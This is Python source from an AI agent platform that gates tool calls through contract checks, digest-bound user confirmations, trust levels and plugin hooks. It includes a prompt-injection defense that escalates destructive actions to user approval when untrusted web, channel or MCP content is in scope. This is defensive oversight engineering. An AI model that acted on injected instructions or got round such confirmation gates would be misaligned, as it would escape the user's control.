    ) -> dict | None:
        """Refusals that must be decided BEFORE an ask is recorded, or the
        user would be shown an Approve button for an action the engine will
        refuse anyway (a financial site, a ref outside any form, a stale
        ref; an MCP tool that is unknown, pending review, on a server no
        longer reviewed or not connected)."""
        if contract_action == "call_mcp_tool":
            # Pure: the client's own pre-call refusal reads its tables only.
            client = self._mcp_client_for_gate()
            refusal_fn = getattr(client, "call_refusal", None) if client is not None else None
            if not callable(refusal_fn):
                return None
            refusal = refusal_fn(tool_name)
            return dict(refusal) if isinstance(refusal, dict) else None
        if contract_action != "browser_submit":
            return None
        # Pure: the preview was attached by the ASYNC tool path (see
        # _browser_submit_summary for why nothing here may call the engine).
        prev = (tool_input or {}).get("_preview")
        if not isinstance(prev, dict) or prev.get("ok"):
            return None
        return {"ok": False, "error": f"browser_submit refused before asking: {prev.get('message')}", **{k: v for k, v in prev.items() if k != "ok"}}

    def _contract_confirmation_gate(
        self,
        contract_action: str,
        tool_name: str,
        tool_input: dict | None,
        reason: str,
        reason_text: str = "",
    ) -> dict | None:
        """THE decision point for a confirmation-gated tool call.

        Returns None to proceed (a live user approval was consumed), or a
        structured needs_confirmation result: the action is recorded as
        pending and the LLM is instructed to relay exactly what is pending
        and how to approve it ('confirm') or decline ('cancel'). In
        autonomous scopes (no conversation) the call is refused outright —
        there is nobody to ask, and executing anyway is what this gate
        exists to prevent.
        """
        from agntspace.agent_execution.approvals import operation_digest
        from agntspace.security.confirmations import TARGET_BOUND_ACTIONS  # noqa: PLC0415

        gate = self._confirm_gate
        conversation_id = current_conversation_id()
        refused = self._confirmation_precheck(contract_action, tool_input, tool_name)
        if refused is not None:
            return refused
        summary = self._confirmation_summary(contract_action, tool_input, tool_name=tool_name)
        # The display string alone may truncate or mask fields. Bind every
        # argument, and also the resolved mailbox or preview on literal cards.
        arguments = tool_input or {}
        if contract_action == "browser_submit" and isinstance(arguments.get("_preview"), dict):
            # ScreenPool adds a fresh timestamp on every read. Keep its raw
            # form digest even when two masked previews look identical.
            preview = {k: v for k, v in arguments["_preview"].items() if k != "at"}
            arguments = {**arguments, "_preview": preview}
        binding: dict[str, Any] = {"tool": tool_name, "arguments": arguments}
        if contract_action == "send_email" and arguments.get("attachments"):
            from agntspace.integrations.email_outbound import ReviewedAttachments

            files = arguments["attachments"]
            if not isinstance(files, ReviewedAttachments):
                return {"error": "The attachment revisions could not be verified. Nothing was sent.", "sent": False}
            binding["attachment_revisions"] = files.binding
        if contract_action in self._LITERAL_PAYLOAD_ACTIONS:
            binding["card"] = summary
        try:
            digest = operation_digest(contract_action, binding)
        except (TypeError, ValueError, UnicodeError):
            return {"error": "Could not verify the exact tool arguments. The action was not performed."}
        approval_target = {"payload_digest": digest}
        if contract_action in TARGET_BOUND_ACTIONS:
            # Only an approval given for THIS card may run this call.
            approval_target["archive_summary"] = summary
        if conversation_id and gate.consume(conversation_id, contract_action, **approval_target):
            self._log_activity(
                "contract", "confirmation_approved_execution",
                f"Executing user-confirmed action: {tool_name} ({contract_action})",
                {"tool": tool_name, "action": contract_action, "reason": reason},
                importance="medium",
            )
            return None
        pending = gate.request(
            conversation_id, contract_action, tool_name, summary, reason, reason_text,
            payload_digest=digest,
        )
        if pending is None:
            # Autonomous scope — no user present, nothing can arm the gate.
            self._log_activity(
                "contract", "confirmation_refused_autonomous",
                f"Refused {tool_name} ({contract_action}): requires confirmation "
                f"but no user is present in this scope",
                {"tool": tool_name, "action": contract_action, "reason": reason},
                importance="high",
            )
            return {
                "error": (
                    f"Action '{contract_action}' requires the user's confirmation, "
                    f"but this is an autonomous background scope with no user "
                    f"present. The action was NOT performed and has been logged. "
                    f"Do not retry it here."
                ),
                "needs_confirmation": True,
                "reason": reason,
                "autonomous_refusal": True,
            }
        from agntspace.security.confirmations import ConfirmationGate as _CG
        return _CG.needs_confirmation_result(pending, always_allowed=gate.can_always_allow(pending))

    async def _review_zero_tool_reply(self, repair, request, reply, conversation_id, model_kwargs) -> bool:
        rejected, review = await repair.review_completion_claim(self._llm, request, reply, **model_kwargs)
        if review is not None:
            resolved_model = self._resolved_model_form(review.model)
            await self._record_cost(
                review.input_tokens, review.output_tokens, conversation_id, "chat",
                cache_read_tokens=review.cache_read_tokens, cache_write_tokens=review.cache_write_tokens,
                provider_cost=review.provider_cost, model=resolved_model,
                attribution=getattr(review, "attribution", None),
            )
        return rejected

    def _has_unconsumed_confirmation(self, conversation_id: str, user_message: str) -> bool:
        """An approval is permission, not evidence that its action ran."""
        # A later question or cancellation must not force an old approval to
        # execute. Use the gate's principal-only, multilingual classifier.
        if self._confirm_gate.classify_reply(user_message) != "affirm":
            return False
        return any(p.armed and not p.consumed_turn
                   for p in self._confirm_gate.pending_for(conversation_id))

    def _confirmation_turn_start(
        self, conversation_id: str, user_message: str, skip_user_add: bool,
    ) -> str:
        """Per-turn taint + confirmation bookkeeping. Runs at the top of every
        chat turn, BEFORE history replay.

        1. Resets the untrusted-content taint so it is re-derived from what
           this turn actually contains (live envelope below; history replay
           re-marks via sanitize_for_llm). Kills the forever-latch that made
           channel conversations permanently untrusted.
        2. Classifies the live principal message against pending
           confirmations (deterministic multilingual match — enveloped text
           never classifies, so external content cannot confirm).

        Returns a system-prompt note ("" when nothing changed) telling the
        LLM an approval was granted (re-issue the call) or declined.
        """
        try:
            from agntspace.security.prompt_guard import (
                has_envelope,
                mark_scope_untrusted,
                reset_scope_untrusted,
            )
            reset_scope_untrusted()
            if has_envelope(user_message):
                mark_scope_untrusted()
        except Exception:
            log.debug("turn-start taint reset failed", exc_info=True)
        if skip_user_add:
            return ""
        try:
            gate = self._confirm_gate
            verdict, affected = gate.classify_and_update(conversation_id, user_message)
            # A2: the note also carries the conversation's recent declines
            # (Rule 27) even when nothing was armed or voided this turn.
            note = gate.turn_note(conversation_id, verdict, affected)
            handoff_note = self._handoff_turn_note(conversation_id)
            return "\n\n".join(p for p in (note, handoff_note) if p)
        except Exception:
            log.debug("confirmation turn-start hook failed", exc_info=True)
        return ""

    def _handoff_turn_note(self, conversation_id: str) -> str:
        """Bots B3: what the model needs to know about browser handoffs in
        this thread — a pending one (do not touch that screen; wait) and
        ones the user finished since the last turn (carry on; the agent
        learns only that it completed, never what was typed)."""
        broker = getattr(getattr(self._tool_executor, "_app_state", None), "browser_handoffs", None)
        if broker is None or not conversation_id:
            return ""
        try:
            pending = list(broker.awaiting(conversation_id))
            recent = [h for h in broker.list() if h.get("conversation_id") == conversation_id and h.get("status") != "pending"]
        except Exception:  # noqa: BLE001
            log.debug("handoff turn note failed", exc_info=True)
            return ""
        if not hasattr(self, "_handoffs_noted"):
            self._handoffs_noted: dict[str, set[str]] = {}  # handoff ids already narrated, per conversation
        seen = self._handoffs_noted.setdefault(conversation_id, set())
        parts: list[str] = []
        if pending:
            lines = "; ".join(f"screen {h.screen_id} on {h.host}: {h.kind}" for h in pending)
            parts.append("[HANDOFF PENDING] The user has the browser screen right now (" + lines + "). "
                         "Do NOT call browser tools on that screen; tell the user what the page is asking for if you have not, and wait.")
        finished = [h for h in recent if h.get("id") not in seen]
        for h in finished:
            seen.add(h["id"])
        if finished:
            done = [h for h in finished if h.get("status") == "completed"]
            other = [h for h in finished if h.get("status") != "completed"]
            if done:
                parts.append("[HANDOFF COMPLETED] The user finished " + "; ".join(f"the {h['kind']} step on {h['host']} (screen {h['screen_id']})" for h in done)
                             + ". The screen is yours again — re-read it with browser_read before acting; you were not shown what they entered.")
            if other:
                parts.append("[HANDOFF ENDED] " + "; ".join(f"the {h['kind']} step on {h['host']} was {h['status'].replace('_', ' ')}" for h in other)
                             + ". Do not retry that step; ask the user how to proceed.")
        return "\n\n".join(parts)

    def _untrusted_scope_escalation(
        self, contract_action: str, tool_name: str = "", tool_input: dict | None = None,
    ) -> dict | None:
        """Prompt-injection defense shared by the cloud + local tool paths.

        If the current correlation scope contains untrusted content (scraped
        web, channel message, MCP result) AND this tool call is destructive
        (writes, sends, deletes), escalate to user confirmation even if the
        contract would normally allow it. This is the "if the LLM was tricked,
        at least the user approves first" last-resort defense.
        See docs/threat-model.md §9.1 mitigation #4.

        Escalations route through the confirmation gate, so the user's
        in-band 'confirm' actually satisfies them (pre-2026-08-04 this
        returned a dead-end error nothing could clear). Returns None when
        no escalation applies OR a consumed approval lets the call through.
        Callers skip this entirely when the contract itself requires
        confirmation (no double-prompting — the contract gate already ran).
        """
        _DESTRUCTIVE_ACTIONS = frozenset({
            "write_vault", "send_email", "send_message",
            "delete_vault_file", "reset_wiki", "modify_wiki",
            "manage_channels", "create_task", "modify_project",
            # An MCP tool is opaque: it may send or delete, and nothing on
            # our side can tell. When the user has lifted its confirmation
            # (allow tier, or `mcp:<server>: allow_send`), a turn that read
            # untrusted content still asks first (SEC-01).
            "call_mcp_tool",
        })
        try:
            # User-initiated scopes only (same discrimination as the trust
            # gate): in autonomous pipelines (watcher/wq/skill-* scopes) the
            # enveloped ingest material IS the normal workload — escalating
            # there would refuse every pipeline write with nobody present to
            # confirm. Those paths are gated by contract + trust + the
            # zero-effect detector instead. This also keeps the taint a
            # chat-turn concept, matching where the turn-start reset runs.
            from agntspace.activity.decisions import (
                current_correlation_id as _cur_cid,
            )
            _cid = _cur_cid()
            if not (_cid and _cid.startswith(("chat-", "http-", "channel-"))):
                return None
            from agntspace.security.prompt_guard import is_scope_untrusted
            if not (is_scope_untrusted() and contract_action in _DESTRUCTIVE_ACTIONS):
                return None
            log.warning(
                "Untrusted content in scope — escalating %s to confirmation",
                contract_action,
            )
            return self._contract_confirmation_gate(
                contract_action, tool_name or contract_action, tool_input,
                reason="untrusted_content_escalation",
            )
        except Exception:
            log.debug("untrusted-scope escalation failed open", exc_info=True)
            return None  # Non-fatal: defense-in-depth, not gating

    async def _execute_tool(
        self,
        tool_name: str,
        tool_input: dict,
        *,
        attribution=None,
    ) -> dict:
        """Execute a tool as a child action of the model call that proposed it.

        Local/direct callers retain the legacy path.  Structured model tool
        calls bind their immutable provider attribution around governance,
        dispatch, activity and decision recording, so a retry or parallel turn
        cannot lend its model identity to another action.
        """
        # Keep the mandatory preview enrichment in this public enforcement
        # boundary. Architecture guards inspect _execute_tool directly so a
        # wrapper can never accidentally make browser/financial gates opaque.
        from agntspace.llm.base import arguments_error_result  # noqa: PLC0415

        cut = arguments_error_result(tool_name, tool_input)
        if cut is not None:
            self._log_activity(
                "agent", "tool_arguments_truncated",
                f"{tool_name} was called with arguments cut off at the output limit — not run",
                {"tool": tool_name, **(tool_input.get("_arguments_error") or {})},
                importance="medium",
            )
            return cut
        await self._enrich_for_gate(tool_name, tool_input)

        if attribution is None:
            return await self._execute_tool_impl(tool_name, tool_input)

        from agntspace.llm.attribution import inference_attribution_scope

        with inference_attribution_scope(attribution):
            result = await self._execute_tool_impl(tool_name, tool_input)
            self._log_activity(
                "tool",
                "executed",
                f"{tool_name} executed from attributed model call",
                {
                    "tool": tool_name,
                    "result": (
                        "failed"
                        if isinstance(result, dict) and result.get("error")
                        else "ok"
                    ),
                },
                importance="low",
            )
            return result

    def _tool_contract_target(self, tool_name: str) -> tuple[str | None, str | None]:
        """``(contract_action, integration)`` this tool call is gated under —
        ``ToolRegistry.contract_target``, the ONE resolution every tool path
        shares. An MCP tool resolves to ``call_mcp_tool`` for its server
        (SEC-01); before 2026-12-27 each path skipped ``mcp_*`` names here
        and every gate below with them."""
        if not self._registry:
            return None, None
        resolve = getattr(self._registry, "contract_target", None)
        if callable(resolve):
            action, integration = resolve(tool_name)
            return action, integration
        tool = self._registry._tools.get(tool_name)
        if tool and getattr(tool, "contract_action", None):
            return tool.contract_action, tool.integration
        return None, None

    async def _run_tool_gates(
        self, tool_name: str, tool_input: dict,
    ) -> tuple[dict | None, str | None, Any]:
        """Contract check, confirmation gate, untrusted-content escalation and
        trust check for ONE tool call, in that order — shared by the cloud
        path (``_execute_tool_impl``) and the local path
        (``_execute_local_tool``) so the two cannot drift apart again.

        Returns ``(refusal, contract_action, trust_result)``. A refusal is the
        result the caller returns without running the tool; every refusal is
        also written to the decision record. ``contract_action`` is None when
        the tool declares no action (then no gate applies).
        """
        action, integration = self._tool_contract_target(tool_name)
        if not action:
            return None, None, None
        contract = getattr(self._registry, "_contract", None) if self._registry else None

        # ── contract pre-check (all modes) ────────────────────
        # Catches blocks BEFORE any execution branch so the tool loop
        # never wastes a round on a tool the contract refuses.  The
        # result includes a `contract_blocked` flag the chat loop can
        # detect and break out immediately with a user-facing message.
        _check = None
        if contract:
            _check = contract.check(action, integration=integration)
            if not _check.allowed and not _check.requires_confirmation:
                self._log_activity(
                    "contract", "tool_blocked",
                    f"Contract blocked tool {tool_name}: {_check.reason}",
                    {"tool": tool_name, "action": action},
                    importance="high",
                )
                refusal = {
                    "error": f"Contract blocked: {_check.reason}",
                    "contract_blocked": True,
                }
                await self._record_gate_decision(tool_name, tool_input, action,"blocked", refusal)
                return refusal, action, None

            if action == "send_email" and tool_input.get("attachments"):
                from agntspace.integrations.email_outbound import prepare_attachment_review

                refusal = await asyncio.to_thread(prepare_attachment_review, self._tool_executor, tool_input)
                if refusal:
                    await self._record_gate_decision(tool_name, tool_input, action, "blocked", refusal)
                    return refusal, action, None

            # Contract `confirm` tier — enforced here since 2026-08-04.
            # Previously this fell through and the ToolExecutor's
            # turnstile "confirmed" on the LLM's own retry, which is
            # how confirm-tier actions (update_memory, send_email, …)
            # executed without the user ever being asked.
            if _check.requires_confirmation or action == "delete_transaction":
                _gated = self._contract_confirmation_gate(
                    action, tool_name, tool_input,
                    reason="contract_confirm", reason_text=_check.reason,
                )
                if _gated is not None:
                    await self._record_gate_decision(tool_name, tool_input, action,_gate_verdict(_gated), _gated)
                    return _gated, action, None
            else:
                # Prompt-injection defense: escalate destructive actions to
                # user confirmation when the correlation scope contains
                # untrusted external content. Skipped when the contract gate
                # above already ran (no double-prompting).
                _untrusted = self._untrusted_scope_escalation(action, tool_name, tool_input)
                if _untrusted is not None:
                    await self._record_gate_decision(tool_name, tool_input, action,_gate_verdict(_untrusted), _untrusted)
                    return _untrusted, action, None

        # ── trust pre-check (autonomous actions only) ─────────
        # Trust can ESCALATE (require confirmation) or RELAX (auto-allow).
        # Runs after contract — contract blocks are absolute.
        # User-initiated calls (chat-* / http-* correlation) bypass.
        _trust_result = None
        if self._trust_service:
            from agntspace.activity.decisions import current_correlation_id as _cur_cid
            _cid = _cur_cid()
            # User-initiated correlation prefixes bypass trust gating:
            #   chat-*      — UI chat turn
            #   http-*      — direct REST call (CLI, external client)
            #   channel-*   — messaging channel where the human typed
            #                 the message (WhatsApp, Telegram, Discord,
            #                 Slack, etc.). Agent-initiated outreach
            #                 uses a separate `outreach-*` prefix and
            #                 IS still treated as autonomous.
            _user_prefixes = ("chat-", "http-", "channel-")
            _is_auto = bool(_cid) and not _cid.startswith(_user_prefixes)
            _proactivity = contract.rules.proactivity if contract else "advisor"
            # Autopilot: a temporary user-declared boost. Feeds the SAME
            # max(global_proactivity, domain_trust) gate rather than adding
            # a second one (Rule 18 keeps that formula in one place).
            from agntspace.automation.autopilot import (
                effective_proactivity as _eff_pro,
            )
            _proactivity = await _eff_pro(
                getattr(self, "_autopilot", None), _proactivity,
            )
            _trust_result = self._trust_service.check_tool_trust(
                action, _proactivity, is_autonomous=_is_auto,
            )
            if not _trust_result.action_allowed:
                self._log_activity(
                    "trust", "tool_blocked",
                    f"Trust blocked tool {tool_name}: {_trust_result.reason}",
                    {"tool": tool_name, "action": action,
                     "domain": _trust_result.domain,
                     "effective_level": _trust_result.effective_level},
                    importance="high",
                )
                refusal = {
                    "error": f"Trust blocked: {_trust_result.reason}",
                    "trust_blocked": True,
                }
                await self._record_gate_decision(tool_name, tool_input, action,"trust_blocked", refusal, _trust_result)
                return refusal, action, _trust_result
            # Only escalate if the contract didn't already require confirmation.
            if _trust_result.requires_confirmation and not (
                _check is not None and _check.requires_confirmation
            ):
                # Route through the confirmation gate (2026-08-04):
                # a user's in-band 'confirm' satisfies trust
                # escalations too, instead of the old dead-end
                # needs_confirmation dict the LLM could only retry.
                _gated = self._contract_confirmation_gate(
                    action, tool_name, tool_input,
                    reason="trust_escalation",
                    reason_text=_trust_result.reason,
                )
                if _gated is not None:
                    _gated["trust_level"] = _trust_result.effective_level
                    await self._record_gate_decision(tool_name, tool_input, action,_gate_verdict(_gated), _gated, _trust_result)
                    return _gated, action, _trust_result
        return None, action, _trust_result

    async def _record_gate_decision(
        self, tool_name: str, tool_input: Any, action: str, verdict: str, result: dict,
        trust_result: Any = None,
    ) -> None:
        """One decision row for a call a gate stopped — blocked, refused by
        trust or held for the user's confirmation — the same row the
        orchestrator writes for a subagent's stopped call. Never raises."""
        if not self._decisions:
            return
        try:
            await self._decisions.record(
                actor="main",
                action_type="tool",
                action_target=tool_name,
                contract_action=action,
                contract_result=verdict,
                triggered_by="chat_tool",
                context_skills=self._active_skills() if hasattr(self, "_active_skills") else [],
                rationale=str(result.get("error") or result.get("message") or verdict)[:300],
                details={
                    "input_keys": sorted(tool_input.keys()) if isinstance(tool_input, dict) else [],
                    "reason": str(result.get("reason") or ""),
                },
                trust_level=getattr(trust_result, "effective_level", "") or "",
                trust_domain=getattr(trust_result, "domain", "") or "",
                result_status="blocked",
                error_type=verdict,
            )
        except Exception:
            log.debug("Decision log record failed for gated tool %s", tool_name, exc_info=True)

    async def _execute_tool_impl(self, tool_name: str, tool_input: dict) -> dict:
        """Execute a tool call — handles built-in, registry, and MCP tools.

        Records a Decision with the active skill context so the user can
        trace back *why* this tool was called.
        """
        result: dict

        # Contract, confirmation, untrusted-content and trust gates — the one
        # sequence shared with the local path (SEC-01: MCP calls included).
        if tool_name == "send_email":
            tool_input = dict(tool_input)
        _refusal, _gate_action, _trust_result = await self._run_tool_gates(tool_name, tool_input)
        if _refusal is not None:
            return _refusal

        # Track last tool's contract action for correction signal domain lookup
        if _gate_action:
            self._last_tool_contract_action = _gate_action

        # ── before_tool_call hook ──────────────────────────────
        # Plugins can veto the call (e.g. budget guard, rate limiter) or
        # rewrite tool_input. Fires AFTER contract gating — plugins can only
        # narrow permissions, never widen them.
        if self._hooks is not None:
            try:
                from copy import deepcopy

                from agntspace.plugins.hooks import HookContext, HookName

                # Plugins may veto approved work, but cannot redirect it or
                # replace the reviewed file references with unbound JSON.
                gate = getattr(self, "_confirmation_gate_obj", None)
                protected = _gate_action in self._LITERAL_PAYLOAD_ACTIONS or (
                    _gate_action and gate is not None and any(
                        p.contract_action == _gate_action and p.consumed_turn and p.payload_digest
                        for p in gate.pending_for(current_conversation_id())
                    )
                )
                pre_ctx = HookContext(
                    hook=HookName.BEFORE_TOOL_CALL,
                    tool_name=tool_name,
                    tool_input=deepcopy(tool_input) if protected else tool_input,
                )
                await self._hooks.fire(HookName.BEFORE_TOOL_CALL, pre_ctx)
                if pre_ctx.veto:
                    return {"error": f"Tool vetoed by plugin: {pre_ctx.veto_reason}"}
                if protected:
                    if pre_ctx.tool_input != tool_input:
                        return {
                            "error": "A plugin changed the reviewed arguments. Request a new decision.",
                            "reason": "approved_arguments_changed",
                        }
                else:
                    tool_input = pre_ctx.tool_input
            except Exception:
                # Hook bus exceptions are non-fatal here — fail_closed semantics
                # are enforced inside HookBus.fire(), which converts handler
                # errors into a veto. Anything that escapes is a bug in the
                # bus itself, not a reason to break the agent loop.
                log.exception("hook bus error in before_tool_call")

        # P1.3 (2026-05-08 night-2) — read-only tool result cache.
        # Lookup happens AFTER the before_tool_call hook (plugins may
        # have mutated the args) but BEFORE the dispatch — so a cache
        # hit returns instantly without paying the dispatch cost.
        #
        # Cache key includes the current correlation_id, so distinct
        # chat turns never share results. The cache is allowlist-only
        # (deny-by-default); tools NOT declared cacheable in
        # `_meta/tool-result-cache/config/cache.yaml` skip the lookup
        # entirely. Mutating tools are uncacheable by design.
        _result_cache = getattr(self, "_tool_result_cache", None)
        from agntspace.security.vault_privacy import strict_enabled
        gate = getattr(getattr(self, "_registry", None), "_contract", None)
        if strict_enabled(getattr(gate, "rules", None)):
            _result_cache = None  # pre-change results may have lost their paths
        _cache_correlation_id = ""
        _cache_lookup_started: float | None = None
        if _result_cache is not None and _result_cache.is_cacheable(tool_name):
            try:
                from agntspace.activity.decisions import current_correlation_id as _cur_cid
                _cache_correlation_id = _cur_cid() or ""
            except Exception:
                _cache_correlation_id = ""
            try:
                _cached = _result_cache.get(
                    tool_name=tool_name,
                    tool_input=tool_input,
                    correlation_id=_cache_correlation_id,
                )
            except Exception:
                # Cache lookup MUST NEVER break dispatch.
                log.debug(
                    "tool_result_cache.get raised — treating as miss",
                    exc_info=True,
                )
                _cached = None
            if _cached is not None:
                # Cache hit — return immediately. Skip the dispatch,
                # skip the after_tool_call hook (the hook already ran
                # on the FIRST call that populated the cache; re-firing
                # would double-bump any side effects).
                #
                # We DO still fire the decision log + skill mutation
                # counter so /decisions shows the LLM made a tool call
                # — just one served from cache.
                if isinstance(_cached, dict) and not tool_call_failed(_cached):
                    try:
                        from agntspace.activity.decisions import note_tool_call
                        note_tool_call()
                    except Exception:
                        pass
                # Annotate the returned dict with the cache marker so
                # downstream tooling (LLM tool-loop summary, decision
                # log details) can distinguish cache hits from fresh
                # calls. We don't mutate the cached object in-place —
                # that would corrupt the cache for the next reader.
                if isinstance(_cached, dict):
                    _cached_response = dict(_cached)
                    _cached_response["_cached"] = True
                else:
                    _cached_response = _cached
                # Quick decision-log breadcrumb so the user sees the
                # cache hit in /decisions without expanding the row.
                if self._decisions:
                    try:
                        await self._decisions.record(
                            actor="main",
                            action_type="tool_call",
                            action_target=tool_name,
                            contract_action="",
                            contract_result="cached",
                            triggered_by="chat_tool",
                            context_skills=[],
                            rationale=f"Tool {tool_name} served from cache",
                            details={
                                "input_keys": (
                                    sorted(tool_input.keys())
                                    if isinstance(tool_input, dict) else []
                                ),
                                "cache_hit": True,
                            },
                        )
                    except Exception:
                        log.debug(
                            "Decision log record failed for cache hit",
                            exc_info=True,
                        )
                return _cached_response
            # Miss — record start time so we can later compute
            # "would-have-cost" (the duration that's now NOT saved
            # because it was a miss; saved duration accumulates only
            # on subsequent hits of this entry).
            import time as _time_local
            _cache_lookup_started = _time_local.perf_counter()

        # Unified dispatcher (Fix 6): resolve async_handler first, then
        # sync handler, then ToolExecutor fallback. Cloud and local paths
        # converge on the same resolution logic — previously cloud mode
        # routed ONLY through ToolExecutor.execute(), silently failing on
        # tools registered via registry.register_tool() with no matching
        # _exec_<name> method (e.g. run_wiki_job, create_kb).
        #
        # Fix 2: time the dispatch so the decision log records wall-clock
        # duration alongside the outcome classification.
        import time as _time
        _dispatch_started_at = _time.perf_counter()
        result = await self._dispatch_tool(tool_name, tool_input)
        _dispatch_duration_ms = int((_time.perf_counter() - _dispatch_started_at) * 1000)

        # P1.3 — populate the cache with this fresh result. Fires
        # AFTER dispatch returned successfully, BEFORE after_tool_call
        # hook (so plugin transforms in after_tool_call don't change
        # what the next cache hit returns — cache mirrors the raw
        # tool result, not the post-hook-transform).
        if (
            _result_cache is not None
            and _result_cache.is_cacheable(tool_name)
            and isinstance(result, dict)
            and "error" not in result
        ):
            try:
                _result_cache.put(
                    tool_name=tool_name,
                    tool_input=tool_input,
                    correlation_id=_cache_correlation_id,
                    result=result,
                    duration_saved_ms=float(_dispatch_duration_ms),
                )
            except Exception:
                log.debug(
                    "tool_result_cache.put raised — cache write skipped",
                    exc_info=True,
                )

        # ── after_tool_call hook ───────────────────────────────
        # Plugins can rewrite tool_result (redaction, transformation, caching).
        # fail_open: handler errors do not abort the call.
        if self._hooks is not None and isinstance(result, dict):
            try:
                from agntspace.plugins.hooks import HookContext, HookName
                post_ctx = HookContext(
                    hook=HookName.AFTER_TOOL_CALL,
                    tool_name=tool_name,
                    tool_input=tool_input,
                    tool_result=result,
                )
                await self._hooks.fire(HookName.AFTER_TOOL_CALL, post_ctx)
                if isinstance(post_ctx.tool_result, dict):
                    result = post_ctx.tool_result
            except Exception:
                log.exception("hook bus error in after_tool_call")

        # Record as a verifiable mutation in the current skill scope (if any).
        # Only a call that did not fail counts (``tool_call_failed`` — the
        # same judgement as the circuit breakers and the decision row). This
        # is what Agent.invoke_skill uses to distinguish real work from
        # narration.
        if isinstance(result, dict) and not tool_call_failed(result):
            try:
                from agntspace.activity.decisions import note_tool_call
                note_tool_call()
            except Exception:
                pass

        # Memory provenance window: if this was a memory/knowledge recall
        # tool, stash the returned entity/triple IDs so future tool calls
        # in the same turn can cite them in their decision record.
        _memory_tools = {
            "recall_memory", "deep_memory_recall",
            "query_memory_graph", "query_knowledge",
        }
        if tool_name in _memory_tools and isinstance(result, dict):
            try:
                refs = self._extract_memory_refs(result)
                if refs:
                    self._recent_memory_refs.extend(refs)
                    # Keep the window bounded
                    if len(self._recent_memory_refs) > 50:
                        self._recent_memory_refs = self._recent_memory_refs[-50:]
            except Exception:
                pass

        # Decision log — record WHY this tool was called AND what happened (Fix 2)
        if self._decisions:
            # The action the gates checked — for an MCP tool `call_mcp_tool`,
            # which the registry's own tool table does not hold (SEC-01).
            contract_action = _gate_action or ""
            contract_result = "allowed"
            if isinstance(result, dict) and "Contract blocked" in str(result.get("error", "")):
                contract_result = "blocked"
            if isinstance(result, dict) and result.get("trust_blocked"):
                contract_result = "trust_blocked"
            try:
                skills = self._active_skills() if hasattr(self, "_active_skills") else []
            except Exception:
                skills = []
            _tl = _trust_result.effective_level if _trust_result else ""
            _td = _trust_result.domain if _trust_result else ""

            # Fix 2: classify the outcome so the row answers "did this work?"
            # alongside "was this allowed?". YAML rules from the
            # _meta/tool-outcome-classify skill provide per-tool semantic
            # rules (e.g. run_wiki_job with ingested==0 → zero_effect).
            from agntspace.activity.decisions import classify_tool_result
            _outcome_rules = self._load_tool_outcome_rules()
            _result_status, _error_type = classify_tool_result(
                result,
                duration_ms=_dispatch_duration_ms,
                yaml_rules=_outcome_rules,
                tool_name=tool_name,
            )

            # Rationale reflects the outcome for quick human scan
            if _result_status == "ok":
                _rationale = f"Tool {tool_name} invoked during chat"
            elif _result_status == "zero_effect":
                _rationale = f"Tool {tool_name} completed with no observable effect"
            elif _result_status == "blocked":
                _rationale = f"Tool {tool_name} blocked ({_error_type})"
            elif _result_status == "failed":
                _rationale = f"Tool {tool_name} failed ({_error_type})"
            elif _result_status == "partial":
                _rationale = f"Tool {tool_name} partial success"
            else:
                _rationale = f"Tool {tool_name} invoked during chat"

            # Enrich details with a compact result summary the user can scan
            # in /decisions without expanding the row. Never include full
            # result body — that could contain secrets or tens of KB of text.
            _details = {
                "input_keys": sorted(tool_input.keys()) if isinstance(tool_input, dict) else [],
            }
            if isinstance(result, dict):
                _result_keys = sorted(result.keys())[:12]
                _details["result_keys"] = _result_keys
                if "error" in result and isinstance(result["error"], str):
                    _details["error_preview"] = result["error"][:240]

            try:
                await self._decisions.record(
                    actor="main",
                    action_type="tool",
                    action_target=tool_name,
                    contract_action=contract_action,
                    contract_result=contract_result,
                    triggered_by="chat_tool",
                    context_skills=skills,
                    context_memories=list(self._recent_memory_refs),
                    rationale=_rationale,
                    details=_details,
                    trust_level=_tl,
                    trust_domain=_td,
                    result_status=_result_status,
                    duration_ms=_dispatch_duration_ms,
                    error_type=_error_type,
                )
            except Exception:
                log.debug("Decision log record failed for tool %s", tool_name, exc_info=True)

        return result

    def _load_chat_recovery_rules(self) -> dict:
        """Load YAML from the _meta/chat-recovery skill (Fix 1 + Fix 5 strategy).

        Mtime-gated cache. Returns an empty dict when the skill or file is
        missing — the engine then uses conservative hardcoded defaults
        tagged ``# arch:deterministic`` below.
        """
        import yaml

        if not self._skill_loader:
            return getattr(self, "_recovery_rules_cache", {}) or {}
        skills_dir = self._skill_loader._skills_dir
        config_path = skills_dir / "_meta" / "chat-recovery" / "config" / "recovery.yaml"
        if not config_path.is_file():
            self._recovery_rules_cache = {}
            self._recovery_rules_mtime = 0.0
            return {}
        try:
            mtime = config_path.stat().st_mtime
        except OSError:
            return getattr(self, "_recovery_rules_cache", {}) or {}

        cached_mtime = getattr(self, "_recovery_rules_mtime", None)
        cached = getattr(self, "_recovery_rules_cache", None)
        if cached is not None and cached_mtime == mtime:
            return cached

        rules: dict = {}
        try:
            with open(config_path, encoding="utf-8") as fh:
                loaded = yaml.safe_load(fh) or {}
            if isinstance(loaded, dict):
                rules = loaded
        except Exception:
            log.warning("Failed to load chat-recovery rules", exc_info=True)

        self._recovery_rules_cache = rules
        self._recovery_rules_mtime = mtime
        return rules

    # Conservative defaults — used only when the skill YAML is missing or
    # malformed. Tagged arch:deterministic because the engine must still
    # function with no skill config on first boot or after a user wipe.
    _RECOVERY_DEFAULTS = {  # arch:deterministic — fallback when chat-recovery YAML absent
        "circuit_breaker": {
            "min_rounds_before_break": 2,
            "error_rate_threshold": 0.6,
            "window_size_rounds": 2,
        },
        "exhaustion": {
            "directive": (
                "Summarise what actually happened in this turn. ONLY report "
                "on the tool calls that actually ran. Be explicit about "
                "failures. End with one concrete next step. 3-6 sentences."
            ),
            "max_summary_tokens": 400,
        },
        "fallback": {
            "template": (
                "⚠ I attempted {tools_attempted} tool call(s) this turn but "
                "couldn't complete a summary. {success_count} succeeded; "
                "{error_count} failed. You can check /decisions for the "
                "full causal chain, or retry this request."
            ),
        },
    }

    # -------- Move 3 — Skill catalog YAML loader --------

    _SKILL_CATALOG_DEFAULTS = {  # arch:deterministic — fallback for missing/broken YAML; the catalog YAML lives at defaults/skills/_meta/skill-catalog/config/catalog.yaml and is the user-tunable surface
        "mode": "full",
        "hybrid_top_n": 10,
        "always_full": [],
        # B7: Capabilities-section mode — "full" fallback preserves legacy
        # when the YAML is missing; the shipped YAML opts into "compact".
        "capabilities_mode": "full",
        # Move 3 follow-up: main-agent Voyager auto-injection of matched
        # skill bodies per turn. No-op when mode=full. See SKILL.md.
